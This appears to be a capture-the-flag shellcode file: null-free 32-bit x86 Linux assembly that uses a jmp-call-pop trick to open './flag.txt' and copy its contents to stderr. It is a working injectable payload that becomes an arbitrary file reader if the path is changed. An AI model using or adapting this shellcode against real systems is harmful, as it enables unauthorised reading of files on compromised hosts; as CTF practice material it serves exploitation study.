SECTION .text
global  _start

_start:
	jmp _end
_open:
	pop esi
	xor eax, eax
	mov byte [esi+0xa], al
	xor eax, eax
	mov al, 0x5
	mov ebx, esi
	xor ecx, ecx
	xor edx, edx
	int 0x80
	sub esp, 0x7f
	sub esp, 0x7f
	mov esi, eax
	nop
	jmp _readwrite
	nop
	
_readwrite:
	mov ebx, esi 
	mov ecx, esp
	xor eax, eax
	add eax, 0x7f
	add eax, 0x7f
	mov edx, eax	
	xor eax, eax
	mov al, 0x3
	int 0x80

	mov edx, eax
	xor ebx, ebx
	inc ebx
	inc ebx
	mov ecx, esp
	xor eax, eax
	mov al, 0x4
	int 0x80

	xor edx, edx
	cmp eax, edx
	nop
	jg _readwrite
	nop
	jmp _exit
	nop
_exit:
	add esp, 0x7f
	add esp, 0x7f
	xor eax, eax
	inc eax
	xor ebx, ebx
	int 0x80


_end:
	nop
	call _open
	db './flag.txt', 0
